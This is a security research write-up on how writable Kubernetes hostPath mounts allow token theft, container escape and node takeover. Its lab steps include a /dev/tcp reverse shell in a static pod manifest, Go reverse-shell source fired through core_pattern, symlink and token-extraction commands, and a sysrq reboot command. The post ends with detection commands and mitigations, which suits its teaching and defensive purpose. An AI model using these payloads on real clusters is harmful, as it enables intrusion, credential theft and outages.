# A Road to Cluster Admin: Walking the Paths to Host Domination

![A Road to Cluster Admin](./a-road-to-cluster-admin.png)

## Table of Contents

- [Introduction](#introduction)
- [Risky HostPath Paths](#high-risk-hostpaths-on-kubernetes-nodes)
  - [Exploiting `/var/log`: Log Directory Manipulation for Token Extraction](#exploiting-varlog-log-directory-manipulation-for-token-extraction)
  - [`/etc/kubernetes/manifests`: Deploying Static Pods](#etckubernetesmanifests-deploying-static-pods)
  - [Abusing Kubelet Pod State Directory for Token & Secret Extraction](#abusing-kubelet-pod-state-directory-for-token--secret-extraction)
  - [Exploiting `/proc/sys`: Kernel Sysctl Manipulation via core_pattern](#exploiting-procsys-kernel-sysctl-manipulation-via-core_pattern)
  - [`/var/lib/kubelet/plugins` – Plugin Directory Manipulation](#varlibkubeletplugins--plugin-directory-manipulation)
  - [Backdooring kubelet with binary replacement](#backdooring-kubelet-with-binary-replacement)
  - [Exploiting `/`: Full Host Filesystem Mount](#exploiting--full-host-filesystem-mount)
- [Mitigations](#detection--mitigation)
- [Conclusion](#conclusion)
- [References](#references)

## Introduction

Kubernetes has become the standard platform for running containerized workloads, offering a robust model for deployment, scaling, and lifecycle management. While containers are inherently ephemeral, many workloads require stable or persistent access to data, configuration files, or host-level resources. To address this, Kubernetes provides several volume types, including the hostPath volume.

A hostPath volume allows a pod to mount a file or directory from the node’s filesystem directly into the container. This is commonly used for log collectors reading from `/var/log`, static pods requiring host-managed configuration, CSI drivers interacting with storage devices, or node-level agents monitoring system state. Kubernetes maps these directories into the container via `spec.volumes` and `volumeMounts`, giving the pod direct visibility and access to the host filesystem.

While hostPath provides flexibility, it also introduces serious security risks. By breaking the isolation between pod and node, it can expose privileged credentials, system APIs, and runtime sockets. Even read-only mounts may leak sensitive data, and read-write mounts can allow direct tampering with the host. Despite these dangers, hostPath is widely used.

If an attacker can deploy a pod or compromise an existing workload with a hostPath mount, they gain direct access to the node’s filesystem.

In this blog, I examine Kubernetes worker node related hostPath mounts, demonstrate how they can be exploited, and highlight the resulting cluster-wide security impact. Each path shows how a pod with seemingly normal access can escalate privileges, escape the container sandbox, and compromise the cluster.

## High-Risk HostPaths on Kubernetes Nodes

### Baseline Requirements for HostPath Exploitation

To exploit the following risky HostPath mounts, an attacker typically would need the following requirements:

- Run as UID 0 (root) inside the container
- [User namespace](https://kubernetes.io/docs/concepts/workloads/pods/user-namespaces/) disabled
- Sufficient Linux capabilities
- Writeable HostPath mount to a sensitive directory
- SELinux permissive or disabled
- AppArmor profile unconfined or not set

*Some paths additionally require specific Kubernetes RBAC privileges, noted individually in each section.*

---

### Exploiting `/var/log`: Log Directory Manipulation for Token Extraction

#### Path

- `/var/log`

#### Additional RBAC required

- `GET` RBAC permissions on the `pods/log` sub-resource

- (Optional) `GET` and `LIST` permissions on `pods/log` and `nodes/log` for broader enumeration

#### Risk Overview

The `/var/log` directory on Kubernetes nodes stores a wide collection of system and application logs, including container logs under `/var/log/pods`. When this directory is mounted into a pod, especially with write permissions, it exposes a subtle but powerful attack primitive.

Because the kubelet retrieves container logs from this directory, an attacker with write access can create **symbolic links** inside `/var/log/pods` that point to any file on the host. When logs are later fetched via kubectl logs or the Kubernetes API, the kubelet follows these symlinks and returns the contents of the referenced host file.

This allows access to highly sensitive node-level files, including:

- SSH private keys

- `/etc/shadow` password hashes

- Kubernetes nodes' configuration files

However, one of the most impactful targets is the service account token store under `/var/lib/kubelet/pods`. Kubernetes writes service account tokens to this directory using the following structure:

```bash
/var/lib/kubelet/pods/
    {PodUID}/
        volumes/kubernetes.io~projected/
            kube-api-access-{suffix}/token
```

To access these tokens via log-based symlink abuse, an attacker needs to reconstruct the full token path. This is feasible because:

- The attacker can read **PodUID**, **namespace**, and **pod name** from `/var/log/pods`

- The directory suffix `kube-api-access-{suffix}` uses a **5‑character alphanumeric value** derived from a known character set (``bcdfghjklmnpqrstvwxz2456789``)

- The search space is small enough for brute-force enumeration

By creating systematic symlinks from `/var/log/pods` into candidate token file paths, the attacker can force the kubelet into returning the service account tokens belonging **to any pod running on the node**.

#### Security Impact

Using this method, the attacker can extract service account tokens for arbitrary pods scheduled on the same worker node.
Depending on the privileges of the compromised service account, this may enable:

- Lateral movement across namespaces

- Privilege escalation via overly-permissive RBAC bindings

- Secret extraction

- Full cluster compromise if a high-privilege service account is obtained

#### Demonstration

To demonstrate this attack path, I developed [k8s‑token‑hunter](https://github.com/ReemRotenberg/k8s-token-hunter), an automated tool written in Go. When run inside a pod with a writable `/var/log` hostPath mount, the tool:

1. Enumerates namespaces appearing in `/var/log/pods`

2. Validates whether the provided service account token can read logs in those namespaces

3. Generates symlinks for all possible `kube-api-access-{suffix}` directory combinations

4. Uses brute-force enumeration to locate and exfiltrate service account tokens stored under `/var/lib/kubelet/pods` on the host

The tool supports either:

- The service account token from the pod it runs in, or

- A token supplied by the user

Source code, usage instructions, and implementation details are available here:

<https://github.com/ReemRotenberg/k8s-token-hunter>

*Disclaimer:
The techniques and code described in this section are intended solely for authorized security research and defensive evaluation. Unauthorized access to systems you do not own or operate is illegal and unethical. The authors assume no responsibility for misuse of the tool. Use these techniques responsibly and only with explicit permission.*

#### Attack Flow

Lab [var/log](./labs/var-log-hostpath.yaml): this lab demonstrates how an attacker can abuse a writable `/var/log` hostPath mount to pivot into sensitive host resources.

1. Apply the lab yaml:

    ```bash
    kubectl apply -f ./labs/var-log-hostpath.yaml
    ```

2. Access the attacker pod:

    ```bash
    kubectl exec -it -n var-log-abuse attacker-log-pivot -- bash
    ```

3. Inspect the host logs:

    ```bash
    cd /host-var-log
    ls -R .
    ```

4. Symlink exploit example:

    Replace a container log with a symlink to a sensitive host file:

    ```bash
    cd /host-var-log/pods
    # locate target pod log directory
    ln -sf /etc/passwd ./<target-log-file>.log
    ```

5. Retrieve via Kubernetes API:

    ```bash
    kubectl logs attacker-log-pivot -n var-log-abuse --tail=1
    ```

6. Cleanup:

    ```bash
    kubectl delete -f ./labs/var-log-hostpath.yaml
    ```

---

### `/etc/kubernetes/manifests`: Deploying Static Pods

#### Path

- `/etc/kubernetes/manifests`

#### Risk Overview

The `/etc/kubernetes/manifests` directory stores **Static Pod manifests**. Static Pods are **managed directly by the Kubelet**, rather than the Kubernetes API server, and cannot reference certain API objects (`ServiceAccount`, `ConfigMap`, `Secret`).

When the Kubelet detects a change in this directory, it automatically:

1. Creates or deletes containers according to the manifest

2. Mirrors the Static Pod on the API server as a mirror pod

    *Mirror pods appear on the API server for visibility but cannot be controlled or deleted from the API server; the Kubelet manages them entirely.*

#### Security Impact

By writing a manifest into the `/etc/kubernetes/manifests` directory, an attacker can:

- Deploy pods directly on worker nodes

- Evade API logging, RBAC, and admission controls

- Achieve persistence

- Mirror pods (visible on API server) or, in some environments like EKS, deploy un-mirrored pods, increasing stealth

#### Attack Flow

Lab [manifests-hostpath](./labs/manifests-hostpath.yaml): this lab demonstrates how an attacker can abuse a writable `/etc/kubernetes/manifests` hostPath mount to pivot into sensitive host resources.

1. Deploy the vulnerable pod:

    ```bash
    kubectl apply -f ./labs/manifests-hostpath.yaml
    ```

2. Exec into the manifests-hostpath abuse Pod:

    ```bash
    kubectl exec -it -n hostpath-manifests manifests-abuse -- sh
    ```

3. Deploy a Malicious Static Pod:

    The following Static Pod runs with full privileges, mounts the host’s entire root filesystem, and can establish an outbound connection to a remote TCP listener.

    Inside the pod:

    ```bash
    cat <<EOF > /host/manifests/evil-static-pod.yaml
    apiVersion: v1
    kind: Pod
    metadata:
    name: static-pod
    namespace: kube-system
    spec:
    hostNetwork: true
    hostPID: true
    hostIPC: true
    containers:
    - name: ubuntu-container
        image: ubuntu
        securityContext:
        privileged: true
        volumeMounts:
        - name: host
            mountPath: /host
        command: ["bash", "-c"]
        args: ["bash -i >& /dev/tcp/<manifest's pod IP address>/<PORT> 0>&1"]
    volumes:
    - name: host
        hostPath:
        path: /
    EOF
    ```

    As soon as this file is written, the Kubelet detects it and starts the Static Pod.

4. Wait for the Kubelet to Create the Static Pod on the node (via container runtime):

    ```bash
    crictl ps | grep *-static-pod
    ```

    Mirror pod appears on the API server:

    ```bash
    kubectl get pods -A | grep *-static-pod
    ```

---

### Host Escape via Exposed Container Runtime Interface

#### Path

- Writable CRI socket (e.g., `/run/containerd/containerd.sock`, `/var/run/crio/crio.sock`)

#### Additional Requirements

- Optional: `spec.hostNetwork` set to `true` (in order to attach to a running container or exec commands on it)

   *No Kubernetes RBAC permissions are required.*

#### Risk Overview

Kubernetes worker nodes rely on a Container Runtime Interface (CRI) to manage container lifecycles. When a CRI socket is mounted into a pod, the pod gains direct, unmediated access to the host’s container runtime API, bypassing all Kubernetes authorization, admission, and policy controls. Using standard tools like crictl, an attacker can enumerate, stop, or modify containers, deploy new privileged workloads, and directly manipulate the host filesystem. Exposure of the runtime socket provides full node compromise and a reliable path for escaping the container sandbox.

#### Security Impact

- Full node access via the container runtime

- Ability to deploy privileged or host-mounted containers

- Direct manipulation of running workloads or host filesystem

- Complete bypass of Kubernetes RBAC and admission controls

- Potential lateral movement and cluster-wide impact

#### Attack Flow

1. Access a pod with the CRI socket mounted

    ```bash
    kubectl apply -f ./labs/runtime-socket-hostpath.yaml
    ```

2. Use `crictl` (or equivalent runtime client) to list containers on the host:

    ```bash
    crictl -r /host/run/containerd/containerd.sock ps -a
    ```

3. Start a privileged container or execute commands inside an existing one:

    ```bash
    crictl -r /host/run/containerd/containerd.sock exec -it <container_id> /bin/bash
    ```

---

### Abusing Kubelet Pod State Directory for Token & Secret Extraction

#### Path

- `/var/lib/kubelet/pods`

#### Risk Overview

The directory `/var/lib/kubelet/pods` stores pod‑level state managed by the kubelet on a worker node.
This includes container volumes, projected service‑account tokens, environment files, secret mappings, and configuration data specific to each running pod.
When this directory is exposed to a container through a hostPath mount, the container gains direct access to sensitive runtime artifacts.

Because the kubelet stores projected service-account tokens under this directory—organized by pod UID and volume structure—an attacker with access to this path can enumerate pods running on the node, discover token locations, and read them directly. These tokens grant the same permissions as the target workloads, enabling privilege escalation, lateral movement, or cluster takeover.
Access to this directory also exposes other sensitive items such as secret volume data, environment variables, and container runtime metadata.

#### Security Impact

- Access to service account tokens from any pod running on the same node

- Exposure of secrets mounted as volumes

- Access to sensitive pod environment configurations and credentials

#### Attack Flow

Lab: [kubelet-pods-hostpath](./labs/kubelet-pods-hostpath.yaml) this lab demonstrates how an attacker can abuse a writable `/var/lib/kubelet/pods` hostPath mount to pivot into sensitive host resources.

1. Deploy a pod with `/var/lib/kubelet/pods` mounted.

    ```bash
    kubectl apply -f ./labs/kubelet-pods-hostpath.yaml
    ```

2. Exec into the pod

    ```bash
    kubectl exec -it -n hostpath-kubelet-pods kubelet-pods-abuse -- /bin/sh
    ```

3. check service account tokens RBAC permissions

    ```bash
    # List all pods on the node
    ls -R /host-kubelet-pods

    # Extract a token from another pod
    cat /host-kubelet-pods/*/volumes/kubernetes.io~secret/*/token
    
    export TOKEN=$(cat /host/var/lib/kubelet/pods/{<}podUUID}/volumes/kubernetes.io~projected/kube-api-access-{Suffix}/token)

    # check sa RBAC permissions
    kubectl auth can-i --list --token=$TOKEN
    ```

### Exploiting `/proc/sys`: Kernel Sysctl Manipulation via core_pattern

#### Path

- `/proc/sys/kernel/core_pattern`

#### Additional Requirements

- Execute or compile helper binaries within the pod

### Risk Overview

`/proc` is a virtual filesystem that Linux uses to expose kernel state, configuration interfaces, and runtime tunables.
A subset of these files—under `/proc/sys`, correspond directly to sysctl parameters that control networking, namespaces, kernel hardening, and crash‑handling behavior.

One such file, `/proc/sys/kernel/core_pattern`, determines how core dumps are generated when a process receives certain fatal signals (see core(5) appendix). Normally, it defines the filename and location of the core dump.

However, since Linux 2.6.19, if the file begins with a pipe (|), the remaining string is treated as a command to be executed every time any process on the host produces a core dump.
This means that by modifying `core_pattern`, an attacker can trigger arbitrary command execution on the worker node simply by causing a crash in any userspace program.

This makes a writable `core_pattern` HostPath mount a powerful container‑escape primitive.
For a detailed background on this technique, reference:
<https://pwning.systems/posts/escaping-containers-for-fun/>

#### Security Impact

With write access to `/proc/sys/kernel/core_pattern`, an attacker can:

- redirect core dumps to a malicious binary

- trigger execution of arbitrary commands on the host

- escalate from container to full node execution

- establish a fully interactive reverse shell

- persist by modifying host‑level crash‑handling behavior

By crashing a process inside the pod, the attacker forces the worker node’s kernel to invoke the malicious handler, resulting in a container breakout.

#### Attack Flow

Lab: [core_pattern](./labs/corepattern-hostpath.yaml), this lab demonstrates how an attacker can abuse a writable `/proc/sys/kernel/core_pattern` hostPath mount to pivot into sensitive host resources.

1. Deploy vulnerable lab yaml and exec into the malicious pod

    ```bash
    kubectl apply -f ./labs/corepattern-hostpath.yaml

    kubectl exec -it -n sysctl-abuse-ns corepattern-escape-lab -- /bin/bash
    ```

2. Create a persistent reverse shell handler
    Create `/tmp/reverse.go`:

    ```go
    // reverse.go
    // replace <IP> and <PORT>
    package main

    import (
        "net"
        "os/exec"
        "time"
    )

    func main() {
        reverse("<IP>:<PORT>")
    }

    func reverse(host string) {
        c, err := net.Dial("tcp", host)
        if err != nil {
            if c != nil {
                c.Close()
            }
            time.Sleep(time.Minute)
            reverse(host)
        }
        cmd := exec.Command("/bin/bash")
        cmd.Stdin, cmd.Stdout, cmd.Stderr = c, c, c
        cmd.Run()
        c.Close()
        reverse(host)
    }
    ```

3. Create a binary that intentionally crashes

    Create `/tmp/crash.go`:

    ```go
    package main

    import (
        "fmt"
        "os"
        "os/signal"
        "syscall"
    )

    func main() {
        sigChan := make(chan os.Signal, 1)
        signal.Notify(sigChan, syscall.SIGABRT)
        go func() { fmt.Println("Working...") }()
        sig := <-sigChan
        fmt.Printf("Got signal: %v, aborting...\n", sig)
    }
    ```

4. Compile both binaries

    ```bash
    go build /tmp/reverse.go
    go build /tmp/crash.go
    ```

5. Locate the OverlayFS upperdir path of the container

    (This provides an absolute path on the host filesystem.)

    ```bash
    overlay=$(mount | sed -n 's/.*\perdir=\([^,]*\).*/\1/p')
    ```

6. Abuse the host’s core_pattern

    Overwrite the core dump handler to point to the new reverse shell binary:

    ```bash
    echo "|$overlay/tmp/reverse" > /host/core_pattern
    ```

7. Trigger a crash and catch the shell

    ```bash
    # In one window (attacker shell):

    nc -nlvp 9911


    # In the pod:

    sleep 5 && /tmp/crash &
    ```

    Once the crash occurs, the kernel on the host executes the reverse shell payload, resulting in a host‑level shell.

---

### `/var/lib/kubelet/plugins` – Plugin Directory Manipulation

*To be written...*

---

### Backdooring kubelet with binary replacement

*To be written...*

---

### Exploiting `/`: Full Host Filesystem Mount

Mounting the entire host filesystem (`/`) with write access is the most dangerous hostPath configuration. It implicitly includes every risky path discussed earlier and exposes additional critical directories that can be abused for full node or cluster compromise.

Examples include:

- `/root` – exposes highly sensitive user data such as SSH keys (e.g., `/root/.ssh/authorized_keys`).

- `/etc` – provides access to system-level configuration files and OS settings.

- `/proc` and `/sys` – allow modification of kernel parameters, extraction of host information, and potential container escape. For example: `echo b > /proc/sysrq-trigger   # Reboots the host`

- `/etc/kubernetes/pki` – contains private/public TLS keys used by the kubelet and API server.

In short, mounting `/` with write permissions effectively hands an attacker complete control over the node, making it a severe security risk. This reinforces the core lesson of this article: hostPath volumes must be used with extreme caution, and exposing critical host paths can have cluster-wide consequences.

## Detection & Mitigation

```bash
# Detect pods mounting /var/log
kubectl get pods -A -o=jsonpath='{range .items[?(@.spec.volumes[*].hostPath.path=="/var/log")]}{.metadata.namespace}/{.metadata.name}{"\n"}{end}'

# Detect pods mounting /var/lib/kubelet/pods
kubectl get pods -A -o=jsonpath='{range .items[?(@.spec.volumes[*].hostPath.path=="/var/lib/kubelet/pods")]}{.metadata.namespace}/{.metadata.name}{"\n"}{end}'

# Detect pods mounting Kubernetes Static Pod path (/etc/kubernetes/manifests)
kubectl get pods -A -o=jsonpath='{range .items[?(@.spec.volumes[*].hostPath.path=="/etc/kubernetes/manifests")]}{.metadata.namespace}/{.metadata.name}{"\n"}{end}'

# Detect pods mounting container runtime sockets (containerd, CRI-O, Docker)
kubectl get pods -A -o json | jq -r '.items[] | select(
  .spec.volumes[]?.hostPath.path=="/run/containerd/containerd.sock" or
  .spec.volumes[]?.hostPath.path=="/var/run/docker.sock" or
  .spec.volumes[]?.hostPath.path=="/run/crio/crio.sock"
) | .metadata.namespace + "/" + .metadata.name'

# Detect pods mounting /proc/sys/kernel/core_pattern
kubectl get pods -A -o=jsonpath='{range .items[?(@.spec.volumes[*].hostPath.path=="/proc/sys/kernel/core_pattern")]}{.metadata.namespace}/{.metadata.name}{"\n"}{end}'

# Detect pods mounting the kubelet plugin directories
kubectl get pods -A -o json | jq -r '.items[] | select(
  .spec.volumes[]?.hostPath.path=="/var/lib/kubelet/plugins" or
  .spec.volumes[]?.hostPath.path=="/var/lib/kubelet/plugins_registry"
) | .metadata.namespace + "/" + .metadata.name'

# Detect pods mounting the root filesystem (/)
kubectl get pods -A -o=jsonpath='{range .items[?(@.spec.volumes[*].hostPath.path=="/")]}{.metadata.namespace}/{.metadata.name}{"\n"}{end}'
```

Mitigating risky HostPath mounts requires enforcing guardrails at multiple layers of the Kubernetes stack. At deploy time, use admission control policies (Kyverno, OPA Gatekeeper) and Pod Security Standards to block containers requesting host-mounted paths or privileged capabilities. Strengthen isolation with tight RBAC, read-only root filesystems, and node-level hardening (AppArmor/SELinux). For runtime visibility, rely on kernel-level detection engines such as Falco, or Tracee to alert on HostPath access, node-filesystem writes, or syscall patterns indicative of breakout attempts

## Conclusion

In this article, we focused on specific Kubernetes hostPath paths that break privilege boundaries, creating opportunities for lateral movement, privilege escalation, and full cluster compromise. HostPath volumes are powerful but risky—misuse can bypass the security containers are meant to enforce. Avoid them unless absolutely necessary, and tightly restrict their use whenever required.

## References

1. Kubernetes Documentation — HostPath Volumes  
   <https://kubernetes.io/docs/concepts/storage/volumes/#hostpath>  

2. Kubernetes Debugging with `crictl`  
   <https://kubernetes.io/docs/tasks/debug/debug-cluster/crictl/>  

3. Kubernetes Static Pods  
   <https://kubernetes.io/docs/tasks/configure-pod-container/static-pod/>  

4. Kubernetes — `rand.go` (GitHub)  
   <https://github.com/kubernetes/rand.go>  

5. Felix Wilhelm — *Escaping Containers for Fun and Profit*  
   <https://pwning.systems/posts/escaping-containers-for-fun/>  

6. Linux Man Pages — core(5)  
   <https://man7.org/linux/man-pages/man5/core.5.html>  

7. Aqua Security — *Kubernetes Pod Escape via Log Mounts*  
   <https://www.aquasec.com/blog/kubernetes-security-pod-escape-log-mounts/>
